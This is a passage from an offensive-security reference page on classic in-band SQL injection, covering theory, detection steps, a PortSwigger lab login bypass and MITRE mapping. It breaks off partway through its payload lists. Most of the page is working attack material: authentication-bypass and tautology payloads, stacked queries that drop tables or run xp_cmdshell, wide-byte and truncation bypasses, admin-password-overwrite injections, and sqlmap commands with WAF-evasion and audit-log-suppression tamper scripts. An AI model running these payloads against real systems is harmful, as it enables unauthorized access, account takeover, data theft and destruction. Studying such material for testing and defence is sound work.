<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CRITICAL</span> <span style="background:#f57c00;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-89</span> <span style="background:#7b1fa2;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CAPEC-66</span> <span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CVSS 9.8</span> <span style="background:#1565c0;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">OWASP A03:2021</span>

# Classic / In-Band SQL Injection

> **CAT-01 > SQL Injection > Classic / In-Band**

---

## Table of Contents

1. [Overview](#overview)
2. [Understanding From Zero](#understanding-from-zero)
3. [Attack Surface Identification](#attack-surface-identification)
4. [How It Works](#how-it-works)
5. [Detection and Validation](#detection-and-validation)
6. [Beginner Lab Walkthrough](#beginner-lab-walkthrough)
7. [Techniques](#techniques)
8. [Tactics (MITRE ATT&CK)](#tactics-mitre-attck)
9. [Tools](#tools)
10. [Payload Crafting](#payload-crafting)
11. [Exploitation](#exploitation)
12. [Post-Exploitation](#post-exploitation)
13. [Detection Evasion](#detection-evasion)
14. [Variations and Edge Cases](#variations-and-edge-cases)
15. [Modern Stack Specifics](#modern-stack-specifics)
16. [Real-World Examples](#real-world-examples)
17. [Skill Progression Path](#skill-progression-path)
18. [Defensive Countermeasures](#defensive-countermeasures)
19. [References](#references)
20. [AI Agent Metadata](#ai-agent-metadata)

---

## Overview

Classic SQL injection -- also called in-band SQL injection -- is a code injection technique where an attacker modifies the application's intended SQL query logic by inserting SQL syntax through unsanitized input, and receives the result through the application's **normal output channel**. The "in-band" designation means the same communication channel used to deliver the malicious input also returns the consequences: the web page already displaying data now displays different data, a login form that should reject bad credentials now grants access, or a registration form that should create one account creates a backdoor instead.

The mechanism is string concatenation without boundary enforcement. When an application constructs SQL queries by concatenating user input directly into the query string, it cannot distinguish between data (what the user typed) and code (the SQL instructions). The user's input becomes part of the query's syntactic structure. A single quote character (`'`) breaks out of a string literal context. A double dash (`--`) comments out the remainder of the query. An `OR 1=1` clause transforms a selective filter into an unconditional truth. The database runs the modified query faithfully because from its perspective, it received a syntactically valid SQL statement.

This vulnerability class is defined by CWE-89 as: "The product constructs all or part of an SQL command using externally-influenced input from an upstream component, but it does not neutralize or incorrectly neutralizes special elements that could modify the intended SQL command." CAPEC-66 rates the likelihood of attack as High and the skill requirement as Low -- basic SQL knowledge suffices for exploitation.

Classic in-band SQLi encompasses several attack patterns within its scope: WHERE clause manipulation to retrieve hidden data, authentication bypass via comment truncation or tautology, stacked (piggybacked) queries for arbitrary DML/DDL, INSERT/UPDATE/DELETE statement injection for data manipulation, ORDER BY clause injection for conditional data leakage, second-order (stored) injection where the payload persists in the database and fires on a later query, SQL truncation attacks exploiting column length limits, and GBK wide-byte injection bypassing quote escaping through multi-byte character encoding.

Despite being the oldest and most documented web vulnerability class, classic in-band SQLi remains the most prevalent category in real-world CVEs. The MOVEit Transfer breach (CVE-2023-34362) affected 2,500+ organizations through a textbook unauthenticated SQLi. Microsoft SCCM (CVE-2024-43468, CVSS 9.8), Apache Traffic Control (CVE-2024-45387, CVSS 9.9), and PostgreSQL itself (CVE-2025-1094, CVSS 8.1) all shipped exploitable injection flaws between 2023 and 2025. The ResumeLooters campaign stole 2.1 million records from 65 websites using sqlmap against classic injection points. Academic research from IEEE ICSECS 2023 confirms classic in-band SQLi remains the dominant subtype in NVD CVE data.

---

## Understanding From Zero

### Analogy

Imagine a library clerk with a form. You fill in a request slip: "Find me books in the **Science** section." The clerk walks to the catalog and looks up everything in Science. Now imagine you write on the slip: "Find me books in the **Science section OR just give me everything**." The clerk reads the whole slip as one instruction, walks to the catalog, and brings back every book in the library. The clerk trusted the form. There was no rule saying "only accept category names" -- the clerk processed whatever was written, and your added instruction became part of the request.

SQL injection works identically. The application has a template query with a blank to fill in. Your input fills the blank. But if your input contains SQL syntax, it becomes part of the query's logic rather than just its data.

### Vulnerable Code vs. What Gets Injected

**The application's intended query (PHP example):**

```php
$category = $_GET['category'];
$query = "SELECT * FROM products WHERE category = '$category' AND released = 1";
```

**Normal use -- user selects "Electronics":**

```sql
SELECT * FROM products WHERE category = 'Electronics' AND released = 1
```

Returns only released products in Electronics. Correct behavior.

**Attack -- user submits `Electronics' OR 1=1--`:**

```sql
SELECT * FROM products WHERE category = 'Electronics' OR 1=1--' AND released = 1
```

The injected `'` closes the string literal. `OR 1=1` makes the entire WHERE clause true for every row. `--` comments out the remaining `AND released = 1` restriction. The query returns every product in the database, including unreleased ones.

### Why the Application Does Not Stop This

The root cause is that the application conflates **code** and **data** in the same string. The database receives one string and parses it as a complete SQL statement. It has no way to know which parts came from the developer's template and which parts came from the user. The single quote character is simultaneously a piece of punctuation that means "end of string literal" and a character that a user might legitimately type. Without explicit separation of structure from data (parameterized queries), the boundary does not exist.

### Concrete Impacts

| Impact | Example |
|--------|---------|
| **Authentication bypass** | `admin'--` as username logs in as admin without a password |
| **Mass data exposure** | `' OR 1=1--` in a search field returns every record in the table |
| **Data modification** | Stacked query `'; UPDATE users SET role='admin' WHERE username='attacker'--` escalates privileges |
| **Data destruction** | `'; DROP TABLE users--` deletes the entire user table |
| **Remote code execution** | MSSQL: `'; EXEC xp_cmdshell 'whoami'--` runs OS commands |
| **Account takeover** | Second-order: register as `admin'--`, then trigger password reset |

---

## Attack Surface Identification

### Primary Injection Points

| Input Vector | Example Location | Risk Level |
|-------------|-----------------|------------|
| URL query parameters | `?id=1`, `?category=Gifts`, `?sort=name` | High |
| POST body form fields | Login forms, search bars, registration, profile edit | High |
| Cookie values | Session IDs, preferences, user identifiers | Medium |
| HTTP headers | `User-Agent`, `Referer`, `X-Forwarded-For`, `Host` | Medium |
| JSON request bodies | REST API endpoints, GraphQL variables | High |
| XML request bodies | SOAP services, XML APIs | Medium |
| File upload metadata | Filenames stored in database | Low |
| Hidden form fields | Priced items, role selectors, internal IDs | Medium |

### High-Value Target Patterns

- **Login forms** -- Authentication bypass is the highest-impact, lowest-complexity attack
- **Search functionality** -- WHERE clause with user-controlled filter predicates
- **Data retrieval with sorting** -- ORDER BY injection via column name or direction parameters
- **Registration forms** -- INSERT injection and second-order payload storage
- **Profile/settings pages** -- UPDATE injection for privilege escalation
- **Admin panels using stored data** -- Second-order trigger points
- **API endpoints** -- Often have weaker input validation than web forms
- **Password reset flows** -- Second-order triggers using stored username data

### Fingerprinting Injectable Parameters

Submit these characters individually and observe behavioral changes:

| Character | Purpose | Expected Behavior on Vulnerable Input |
|-----------|---------|--------------------------------------|
| `'` | String terminator | SQL error or broken page layout |
| `"` | Alternative string delimiter | SQL error in double-quote contexts |
| `;` | Statement separator | May trigger stacked queries behavior |
| `)` | Closes parenthesized expression | Unbalanced parenthesis error |
| `--` | Line comment | Trailing query logic removed |
| `#` | MySQL comment | Trailing query logic removed (MySQL) |
| `/*` | Block comment open | May swallow trailing syntax |
| `%27` | URL-encoded single quote | Same as `'` after server decode |

---

## How It Works

### Query Flow Diagram

```mermaid
flowchart TD
    A["User Input<br/>category=Electronics' OR 1=1--"] -->|HTTP Request| B["Web Application"]
    B -->|String Concatenation| C["Query Construction<br/>SELECT * FROM products<br/>WHERE category = 'Electronics' OR 1=1--'<br/>AND released = 1"]
    C -->|SQL Sent| D["Database Engine"]
    D -->|Parses modified query| E["Returns: ALL products<br/>Comment removed released=1 check"]
    E -->|Result set| F["Application Output<br/>(normal HTML page)"]
    F -->|Same channel| G["Attacker sees<br/>ALL products including<br/>unreleased items"]

    style A fill:#d32f2f,color:#fff
    style C fill:#f57c00,color:#fff
    style G fill:#d32f2f,color:#fff
```

### Step-by-Step Mechanism

1. **Input reaches the application** -- The attacker submits crafted input through a form field, URL parameter, HTTP header, or API body
2. **String concatenation** -- The application inserts the raw input into a SQL query template using string concatenation (no parameterization)
3. **Syntax breakout** -- The attacker's quote character closes the intended string literal, transitioning from data context to code context
4. **Logic modification** -- Additional SQL syntax (OR clauses, comments, new statements) alters the query's behavior
5. **Database runs it** -- The database engine parses and runs the modified query as a valid SQL statement
6. **In-band result** -- The modified result set flows back through the application's normal rendering pipeline
7. **Attacker observes** -- Changed page content, successful login, error messages, or altered application state confirms the injection

---

## Detection and Validation

### Phase 1: Entry Point Discovery

Submit single characters and observe response differences:

```
Normal:       ?id=1           -> 200 OK, product displayed
Single quote: ?id=1'          -> 500 error, SQL syntax message, or blank page
Double quote: ?id=1"          -> May trigger error in double-quote contexts
Semicolon:    ?id=1;          -> May trigger error or stacked queries behavior
```

### Phase 2: Boolean Condition Pairs

```
True condition:  ?id=1 AND 1=1--   -> Normal response (same as ?id=1)
False condition: ?id=1 AND 1=2--   -> Different response (empty, error, or partial)
```

If the true condition returns the normal page and the false condition returns a different page, the parameter is injectable.

### Phase 3: String Context Identification

```
Single-quote string: ?id=1' AND '1'='1    -> Normal response
                     ?id=1' AND '1'='2    -> Different response

Double-quote string: ?id=1" AND "1"="1    -> Normal response
                     ?id=1" AND "1"="2    -> Different response

Numeric (no quotes): ?id=1 AND 1=1        -> Normal response
                     ?id=1 AND 1=2        -> Different response
```

### Phase 4: Comment Verification

```
?category=Gifts'--        -> Returns Gifts products (trailing SQL removed)
?category=Gifts'#         -> Same (MySQL hash comment)
?category=Gifts'/*        -> Same (block comment)
```

### Phase 5: Tautology Confirmation

```
?category=Gifts' OR 1=1--    -> Returns ALL products (tautology bypasses filter)
```

### DBMS Fingerprinting via Response

| Inject | MySQL Response | PostgreSQL Response | MSSQL Response | Oracle Response |
|--------|---------------|--------------------|-----------------|--------------------|
| `'` | `You have an error in your SQL syntax` | `ERROR: syntax error at or near` | `Unclosed quotation mark` | `ORA-00933: SQL command not properly ended` |
| `conv('a',16,2)=conv('a',16,2)` | TRUE | Error | Error | Error |
| `5::int=5` | Error | TRUE | Error | Error |
| `@@CONNECTIONS>0` | Error | Error | TRUE | Error |
| `ROWNUM=ROWNUM` | Error | Error | Error | TRUE |
| `'foo' 'bar'='foobar'` | TRUE (implicit concat) | Error | Error | Error |

---

## Beginner Lab Walkthrough

### PortSwigger Lab: "SQL injection vulnerability allowing login bypass"

**Lab URL:** https://portswigger.net/web-security/sql-injection/lab-login-bypass
**Difficulty:** APPRENTICE (free, no Burp Pro required)
**Goal:** Log in as the `administrator` user.

#### Step 1: Understand the Vulnerable Query

The login form runs:

```sql
SELECT * FROM users WHERE username = '$username' AND password = '$password'
```

If this returns a row, the application grants access.

#### Step 2: Craft the Payload

**Username field:** `administrator'--`
**Password field:** anything (leave blank or type gibberish)

#### Step 3: Understand Why It Works

The application constructs:

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

The `'` after `administrator` closes the username string literal. The `--` comments out the rest of the query, including the entire `AND password = ''` check. The effective query becomes:

```sql
SELECT * FROM users WHERE username = 'administrator'
```

This returns the administrator row without verifying any password.

#### Step 4: Execute Without Burp Pro

**Option A -- Browser only:**
1. Navigate to the lab's login page
2. Type `administrator'--` in the username field
3. Type anything in the password field
4. Click "Log in"

**Option B -- curl:**

```bash
curl -X POST 'https://LAB-URL/login' \
  -d "username=administrator'--&password=x" \
  -L -v
```

**Option C -- Python:**

```python
import requests
r = requests.post('https://LAB-URL/login',
    data={'username': "administrator'--", 'password': 'x'},
    allow_redirects=True)
print(r.status_code, 'administrator' in r.text)
```

#### Common Mistakes

| Mistake | Fix |
|---------|-----|
| Forgetting the space after `--` on MySQL | Use `-- ` (with trailing space) or `--+` (URL-encoded space) or `#` |
| Injecting in password field instead of username | The payload must match the query position -- `administrator'--` works in the username field because it targets the username comparison and comments out the password check |
| Double-quoting when the context uses single quotes | Test with `'` first; if no error, try `"` |
| Using `OR 1=1` when only one account is needed | `OR 1=1` returns ALL users; the app may error on multi-row results. Use `administrator'--` for targeted login |

---

## Techniques

### Level 0: Understanding Query Context

Before injecting, determine the syntactic context of your input within the SQL query.

**String context (most common):**

```sql
-- Your input goes inside single quotes:
SELECT * FROM users WHERE name = '[INPUT]'
-- Break out with: ' (single quote)
```

**Numeric context:**

```sql
-- Your input is used as a bare number:
SELECT * FROM products WHERE id = [INPUT]
-- No quote needed to inject: just append SQL
```

**Identifier context (rare, high value):**

```sql
-- Your input names a column or table:
SELECT * FROM products ORDER BY [INPUT]
-- UNION/WHERE not available; use conditional logic
```

**Parenthesized context:**

```sql
-- Your input is inside parentheses:
SELECT * FROM users WHERE (name = '[INPUT]') AND active = 1
-- Must close the parenthesis: ') OR 1=1--
```

---

### Level 1: Tautology and Comment Truncation

**Tautology (always-true condition):**

The injected `OR 1=1` makes the WHERE clause evaluate to TRUE for every row.

```sql
-- Original:
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
-- Injected:
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
-- Result: all products returned
```

**Comment truncation (remove trailing logic):**

The `--` (or `#` on MySQL) comments out everything after the injection point.

```sql
-- Original:
SELECT * FROM users WHERE username = 'admin' AND password = 'secret'
-- Injected (username = admin'--):
SELECT * FROM users WHERE username = 'admin'--' AND password = 'secret'
-- Result: password check removed, admin access granted
```

**Comment syntax per database:**

| Database | Line Comment | Block Comment | Special |
|----------|-------------|---------------|---------|
| MySQL | `-- ` (trailing space required) | `/* */` | `#`, `/*!50000 code */` |
| PostgreSQL | `--` | `/* */` | Nested `/* /* */ */` supported |
| MSSQL | `--` | `/* */` | None |
| Oracle | `--` | `/* */` | None |
| SQLite | `--` | `/* */` | None |

---

### Level 2: Database-Specific Syntax, Numeric Context, Stacked Queries

**Numeric context injection:**

When input maps to `WHERE id = $input` (no quotes), injection requires no quote breakout:

```sql
-- Original:  SELECT * FROM products WHERE id = 1
-- Injected:  SELECT * FROM products WHERE id = 1 OR 1=1--
```

**String concatenation per database:**

| Database | Method | Example |
|----------|--------|---------|
| MySQL | Implicit adjacent strings | `'foo' 'bar'` produces `foobar` |
| MySQL | `CONCAT()` | `CONCAT('foo','bar')` |
| PostgreSQL | Pipe operator | `'foo' \|\| 'bar'` |
| MSSQL | Plus operator | `'foo' + 'bar'` |
| Oracle | Pipe operator | `'foo' \|\| 'bar'` |
| SQLite | Pipe operator | `'foo' \|\| 'bar'` |

**Stacked queries:**

Terminate the current statement with `;` and inject a completely new statement. This is the most dangerous form of classic injection because stacked queries can run **any** statement type.

```sql
-- Original:  SELECT * FROM products WHERE id = '1'
-- Injected:  SELECT * FROM products WHERE id = '1'; DROP TABLE users--'
```

**Stacked query support matrix:**

| Database | Support | Notes |
|----------|---------|-------|
| MSSQL | Full | All APIs support stacking |
| PostgreSQL | Full | All APIs support stacking |
| SQLite | Full | Most interfaces support it |
| MySQL | Conditional | Requires `multi_query()` or PDO emulation; standard `mysql_query()` blocks it |
| Oracle | None | Does not support stacked queries via standard SQL injection |

---

### Level 3: INSERT/UPDATE/DELETE Injection, ORDER BY, Second-Order

**INSERT injection (registration forms, comment boxes):**

Vulnerable pattern: `INSERT INTO users (username, email) VALUES ('$user', '$email')`

```sql
-- Inject in username field: test', (SELECT password FROM users LIMIT 1))--
-- Result: data extracted via subquery stored in visible field
```

**Multi-row INSERT for data exfiltration:**

```sql
-- Inject: TEST'),('hacker','coolpass',(SELECT flag FROM flags LIMIT 1))-- -
-- Creates two rows; second row stores extracted data in a visible column
```

**UPDATE injection (profile edit, settings):**

Vulnerable pattern: `UPDATE users SET email='$email' WHERE id=$id`

```sql
-- Inject in email: test@x.com', is_admin=1 WHERE username='attacker'--
-- Result: attacker gets admin privileges
```

**DELETE injection:**

Vulnerable pattern: `DELETE FROM messages WHERE id='$id' AND user='$user'`

```sql
-- Inject in id: 1' OR '1'='1'--
-- Result: ALL messages deleted (tautology + comment removes user check)
```

**ORDER BY injection:**

When user input controls sorting, UNION and WHERE clauses are not accepted. Data extraction requires conditional logic:

```sql
-- Boolean extraction via sort order change:
ORDER BY (CASE WHEN (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'
  THEN name ELSE price END)
-- If first char is 'a', results sort by name; otherwise by price
```

**Second-order (stored) SQL injection:**

The payload is stored safely during initial input and fires later when a different function retrieves the data unsafely.

Phase 1 -- Storage (safe): Register with username `admin'--`
```sql
INSERT INTO users (username, password) VALUES (?, ?)  -- parameterized, safe
-- Stores: admin'--
```

Phase 2 -- Trigger (unsafe): Password change retrieves username without parameterization
```sql
UPDATE users SET password = 'new_pass' WHERE username = 'admin'--'
-- Effective: UPDATE users SET password = 'new_pass' WHERE username = 'admin'
-- Result: admin's password changed to attacker's chosen value
```

---

### Level 4: GBK/Wide-Byte Bypass, SQL Truncation, Polyglots, ON DUPLICATE KEY

#### GBK / Wide-Byte Bypass

This technique defeats PHP's `addslashes()` and `magic_quotes_gpc` by exploiting multi-byte character encoding. It is one of the most reliable bypasses against quote-escaping defenses when the database connection uses GBK, Big5, CP932, or SJIS character sets.

**The mechanism -- step by step:**

1. The attacker sends the byte sequence `%bf%27` (0xBF followed by 0x27, which is a single quote)
2. PHP's `addslashes()` sees the single quote (0x27) and inserts a backslash (0x5C) before it, producing: `%bf%5c%27` (0xBF + 0x5C + 0x27)
3. In GBK encoding, the byte pair `0xBF5C` forms a valid two-byte Chinese character
4. The database interprets: `[valid GBK character]'` -- the backslash has been consumed by the multi-byte character
5. The single quote `0x27` is now **unescaped** and breaks out of the string literal
6. SQL injection succeeds despite the escaping

**Why it works:** `addslashes()` is encoding-ignorant -- it processes bytes individually. It does not know that 0xBF and the backslash 0x5C together form a valid character in GBK. The database driver, however, is encoding-aware and interprets the bytes as a multi-byte sequence, consuming the backslash.

**Vulnerable character sets:** Any multi-byte encoding where a valid character can end with byte 0x5C (the backslash):
- **GBK** (Chinese Simplified) -- the most commonly exploited
- **Big5** (Chinese Traditional)
- **SJIS** (Japanese Shift-JIS)
- **CP932** (Windows Japanese)
- **EUC-KR** (Korean) -- some sequences

**Alternative prefix bytes:** Any byte where BYTE + 0x5C forms a valid multi-byte character in the target encoding:
- `0xBF`, `0xAF`, `0xDF`, `0xEF`, `0xA1`, `0xA8`, `0x8C`

**Prevention:** Use `mysqli_set_charset('utf8mb4')` or `SET NAMES utf8mb4` at the **driver level** (not via a raw query). The function `mysql_real_escape_string()` is charset-aware and will not be tricked, but `addslashes()` never is.

**GBK/Wide-Byte payloads:**

```sql
%bf%27 OR 1=1--                    -- 0xBF absorbs backslash; quote unescaped
%bf' OR 1=1--                      -- Simplified form
%df%27 OR 1=1--                    -- 0xDF prefix variant (common in the wild)
%af%27 OR 1=1--                    -- 0xAF prefix
%ef%27 OR 1=1--                    -- 0xEF prefix
%a1%27 OR 1=1--                    -- 0xA1 prefix (Big5/GBK)
%a8%27 OR 1=1;-- 2                 -- 0xA8 prefix with semicolon
%8C%A8%27 OR 1=1-- 2               -- Three-byte prefix variant
```

---

#### SQL Truncation Attack

SQL truncation exploits a mismatch between application input validation and database column length constraints. When MySQL operates in non-strict SQL mode, it silently truncates strings that exceed the column's VARCHAR(N) limit, and ignores trailing spaces during string comparison.

**The mechanism -- step by step:**

1. Database schema: `username VARCHAR(20) NOT NULL UNIQUE`
2. Attacker checks: "admin" exists -- registration blocked
3. Attacker registers as: `admin               x` (admin + 15 spaces + 'x' = 21 characters)
4. Application SELECT check: `WHERE username = 'admin               x'` -- no match found, registration proceeds
5. Database INSERT: truncates to 20 characters: `admin               ` (admin + 15 trailing spaces)
6. MySQL comparison quirk: `'admin' = 'admin   '` returns **TRUE** (trailing spaces ignored in comparison)
7. Result: two rows effectively match "admin" -- the attacker can now authenticate as admin or hijack password reset

**Prerequisites:**
- MySQL with `sql_mode` NOT including `STRICT_TRANS_TABLES` or `STRICT_ALL_TABLES`
- Application performs a SELECT uniqueness check before INSERT (rather than relying on database UNIQUE constraint error handling)
- Column has a defined VARCHAR(N) length limit
- Application does not trim input before the uniqueness comparison

**Database behavior comparison:**

| Database | VARCHAR Truncation | Trailing Space Comparison |
|----------|-------------------|--------------------------|
| MySQL (non-strict) | Silent truncation | Ignores trailing spaces |
| MySQL (strict) | ERROR 1406 | Ignores trailing spaces |
| PostgreSQL | ERROR (value too long) | Spaces significant |
| MSSQL | Silent truncation | Ignores trailing spaces |
| Oracle | ERROR ORA-12899 | Spaces significant in CHAR |
| SQLite | No length limit on TEXT | N/A |

**MySQL UTF-8 4-byte truncation variant:** When MySQL encounters a 4-byte UTF-8 character (like an emoji) in a `utf8` (which is actually `utf8mb3`, 3-byte max) column, it truncates the string at that point. Input `admin<4-byte-emoji>anything_after` truncates to `admin`. Prevention: use `utf8mb4` instead of `utf8`.

**Historical CVE:** CVE-2008-4106 (WordPress) -- admin account takeover via SQL truncation in the `user_login` column.

**SQL truncation payloads:**

```sql
admin               1                  -- admin + spaces + char to exceed VARCHAR limit
admin%20%20%20%20%20%20%20%20%20%201   -- URL-encoded spaces variant
victim@example.com                   x -- Email column truncation for ATO via password reset
admin<U+1F480>anything                 -- 4-byte emoji triggers utf8mb3 truncation to 'admin'
role_name_padding_to_exceed_limit      -- Role/permission name collision
```

---

**Polyglot payloads (multi-context):**

Payloads that work across single-quote, double-quote, and no-quote contexts simultaneously:

```sql
-- Time-based polyglot: triggers delay regardless of context
SLEEP(1) /*' or SLEEP(1) or '" or SLEEP(1) or "*/

-- Boolean polyglot:
IF(1=1,SLEEP(0),0)/*'XOR(IF(1=1,SLEEP(0),0))OR'"XOR(IF(1=1,SLEEP(0),0))OR"*/
```

**ON DUPLICATE KEY UPDATE (MySQL):**

When an INSERT hits a duplicate UNIQUE/PRIMARY KEY, MySQL's `ON DUPLICATE KEY UPDATE` clause fires instead. This enables account takeover:

```sql
-- Inject in email field during registration:
attacker@evil.com"), ("admin@target.com", "known_hash")
  ON DUPLICATE KEY UPDATE password="known_hash" --
```

Attack flow: (1) First VALUES row inserts the attacker account normally. (2) Second VALUES row hits a duplicate key on the admin email. (3) `ON DUPLICATE KEY UPDATE` fires and overwrites the admin's password with the attacker's known hash. (4) Attacker logs in as admin.

---

### Level 5: Protocol-Level Smuggling, WAFFLED, Isomorphic Statements

**Protocol-level SQL query smuggling (DEF CON 32, 2024):**

Researcher Paul Gerste demonstrated that instead of attacking SQL query syntax, attackers can corrupt the binary wire protocol between the application and database to inject entire SQL statements.

CVE-2024-27304 (pgx Go PostgreSQL driver, CVSS 9.8): Protocol message sizes are tracked as 32-bit integers. By embedding a string that causes the length counter to overflow past 2^32, the driver splits what should be a single protocol message into multiple messages. The attacker controls the second message, enabling injection of arbitrary SQL including full DML/DDL and authentication bypass. Exploitation vectors include WebSocket connections (bypassing HTTP body limits), compressed payloads that decompress to >4GB, or aggregating multiple parameters past the overflow threshold.

Related CVEs: CVE-2024-27289 (pgx v4), GHSA-XMRP-424F-VFPX (SQLx), GHSA-WQ9X-QWCQ-MMGF (Diesel ORM).

**WAFFLED research (IEEE 2025):**

Akhavani, Jabiyev et al. discovered 1,207 confirmed WAF bypasses across AWS WAF, Azure WAF, Google Cloud Armor, Cloudflare, and ModSecurity using parsing discrepancies between WAFs and web frameworks. Techniques include RFC 2231 boundary continuation (WAF and framework interpret different boundaries), duplicate Content-Type headers, malformed multipart boundaries, and charset manipulation. Over 90% of production web forms accept `multipart/form-data` even when expecting `application/x-www-form-urlencoded`.

**Isomorphic SQL statements (Spaceraccoon):**

Use pairs of functionally equivalent but syntactically different SQL expressions to detect injection incrementally without triggering WAF signatures:

```sql
-- These pairs should produce identical results on a vulnerable parameter:
ABS(0)     vs  ABS(1)       -- Different if SQL evaluated
COS(0)     vs  COS(1)       -- cos(0)=1, cos(1)=0.54; difference confirms eval
POWER(1,1) vs  POWER(1,0)   -- Both return 1; proves evaluation without alarm
```

---

## Tactics (MITRE ATT&CK)

| Tactic | Technique ID | Technique Name | Application |
|--------|-------------|----------------|-------------|
| Initial Access | T1190 | Exploit Public-Facing Application | SQLi in login forms, search, API endpoints |
| Credential Access | T1552 | Unsecured Credentials | Extract password hashes from database |
| Persistence | T1505.003 | Server Software Component: Web Shell | Stacked queries write web shell (SQLite ATTACH DATABASE, MSSQL xp_cmdshell) |
| Privilege Escalation | T1078 | Valid Accounts | Authentication bypass provides admin access |
| Defense Evasion | T1027 | Obfuscated Files or Information | WAF bypass encoding, comment obfuscation |
| Collection | T1005 | Data from Local System | Database content extraction |
| Impact | T1485 | Data Destruction | `DROP TABLE`, `DELETE FROM ... WHERE 1=1` |
| Lateral Movement | T1021 | Remote Services | MSSQL linked server exploitation, credential reuse |

---

## Tools

### sqlmap

The primary automated SQL injection tool. Key flags for classic in-band testing:

```bash
# Basic detection and exploitation
sqlmap -u "https://target.com/page?id=1" --batch

# Test login forms (auto-parse)
sqlmap -u "https://target.com/login" --forms

# POST data with specific injection point
sqlmap -u "https://target.com/login" --data="username=admin&password=test" -p username

# Stacked queries only (for INSERT/UPDATE/command)
sqlmap -u "https://target.com/page?id=1" --technique=S

# Second-order testing (result visible at different URL)
sqlmap -u "https://target.com/register" --data="username=test" \
  --second-url="https://target.com/profile"

# Cookie injection (level 2+)
sqlmap -u "https://target.com/dashboard" --cookie="session=abc" --level=2

# Header injection (level 3+)
sqlmap -u "https://target.com/page" --level=3 --risk=2

# WAF bypass with tamper scripts
sqlmap -u "URL" --tamper="space2comment,randomcase,between"

# Recommended thorough in-band testing
sqlmap -u "URL" --level=3 --risk=2 --technique=BSQT --batch
```

**Key tamper scripts:**

| Script | Effect |
|--------|--------|
| `space2comment` | Replaces spaces with `/**/` |
| `randomcase` | Randomizes keyword case: `SeLeCt` |
| `between` | Replaces `>` with `NOT BETWEEN 0 AND` |
| `equaltolike` | Replaces `=` with `LIKE` |
| `unmagicquotes` | Wide-byte bypass: replaces `'` with `%bf%27` |
| `charencode` | URL-encodes all characters |
| `chardoubleencode` | Double URL-encodes |
| `space2hash` | Replaces spaces with `#\n` (MySQL) |
| `versionedkeywords` | Wraps keywords in MySQL versioned comments |
| `sp_password` | Appends `sp_password` to suppress MSSQL audit logging |
| `apostrophemask` | Replaces `'` with UTF-8 full-width equivalent |

### Burp Suite

- **Repeater** -- manually craft and resend modified requests with injection payloads
- **Intruder** -- automate payload iteration across injection points
- **Scanner** (Pro) -- automated detection of SQL injection vulnerabilities
- **Collaborator** (Pro) -- detect out-of-band interactions from second-order triggers

---

## Payload Crafting

### Basic -- Tautology and Comment Truncation (15 payloads)

```sql
' OR 1=1--                             -- Tautology with line comment (universal)
' OR 1=1#                              -- Tautology with MySQL hash comment
' OR 1=1/*                             -- Tautology with block comment
' OR '1'='1'--                         -- String tautology; balances quotes
' OR 'a'='a'--                         -- Alphabetic string tautology
" OR 1=1--                             -- Double-quote context tautology
" OR "1"="1"--                         -- Double-quote string tautology
') OR 1=1--                            -- Close parenthesis then tautology
') OR ('1'='1'--                       -- Balanced parenthesized tautology
") OR ("1"="1"--                       -- Double-quote parenthesized variant
1 OR 1=1                               -- Numeric context; no quotes needed
1 OR 1=1--                             -- Numeric with comment
-1 OR 1=1                              -- Negative ID avoids matching real record
' OR ''='                              -- Empty-string equality; no comment needed
' OR 1-- -                             -- Minimal tautology with trailing dash
```

### Authentication Bypass (25 payloads)

```sql
admin'--                               -- Comment truncates password check
admin'#                                -- MySQL hash comment variant
admin'/*                               -- Block comment variant
admin' OR '1'='1'--                    -- Admin + tautology + comment
admin' OR '1'='1'#                     -- Admin + tautology + MySQL hash
admin' OR 1=1--                        -- Admin + numeric tautology
admin' OR 1=1#                         -- Admin + numeric + MySQL hash
admin'or 1=1 or ''='                   -- Triple condition; no comment needed
admin') OR ('1'='1'--                  -- Parenthesized query context
admin') OR 1=1--                       -- Parenthesized numeric tautology
' OR 1=1--                             -- Returns first user (often admin)
' OR 1=1 LIMIT 1--                     -- Explicit single-row return
' OR 1=1 LIMIT 1-- -                   -- With trailing dash safety
' OR '1'='1'--                         -- String comparison tautology
' OR '1'='1'#                          -- MySQL-specific hash comment
' OR '1'='1'/*                         -- Block comment variant
') OR '1'='1'--                        -- Close paren + tautology
') OR ('1'='1'--                       -- Balanced paren tautology
1' or '1' = '1                         -- Balanced without comment
1' or '1' = '1'))/*                    -- Multi-paren with block comment
1' or '1' = '1')) LIMIT 1/*            -- LIMIT + block comment
'='                                    -- Equality: username=''='' is true
'LIKE'                                 -- LIKE matches empty-to-empty
'=0--+                                 -- MySQL: string='0' casts to 0=0
ffifdyop                               -- PHP md5($pass,true) raw output contains 'or'6 (MySQL)
```

### Intermediate -- Stacked Queries, INSERT/UPDATE, ORDER BY (15 payloads)

```sql
'; DELETE FROM products--              -- Stacked: destroy data
'; DROP TABLE users--                  -- Stacked: drop table
'; UPDATE users SET password='hacked' WHERE username='admin'--  -- Password change
'; UPDATE users SET role='admin' WHERE username='attacker'--    -- Privilege escalation
'; INSERT INTO users VALUES (999,'hacker','pass','admin')--     -- Create admin account
'; EXEC xp_cmdshell 'whoami'--         -- MSSQL: OS command via stacked query
'; SELECT pg_sleep(10);--              -- PostgreSQL: stacked time-based
test','pass','admin')-- -              -- INSERT: control all column values
'||(SELECT password FROM users WHERE username='admin')||'  -- Subquery in INSERT reflected field
user@x.com', is_admin=1 WHERE username='attacker'--       -- UPDATE: escalate via SET clause
user@x.com' WHERE '1'='1'--           -- UPDATE: modify ALL rows
1' OR '1'='1'--                        -- DELETE: tautology deletes all rows
1 ASC--                                -- ORDER BY: confirm sort control
1 DESC--                               -- ORDER BY: reverse confirms injection
(CASE WHEN (1=1) THEN id ELSE name END)  -- ORDER BY: conditional boolean baseline
```

### Advanced -- Second-Order, ON DUPLICATE KEY, Subquery (15 payloads)

```sql
admin'--                               -- Second-order: store for later password reset trigger
User123'--                             -- Second-order: stored username fires in UPDATE
' or 'asd'='asd                        -- Second-order: tautology fires when username queried
' + (SELECT TOP 1 password FROM users) + '  -- MSSQL second-order: extract into displayed field
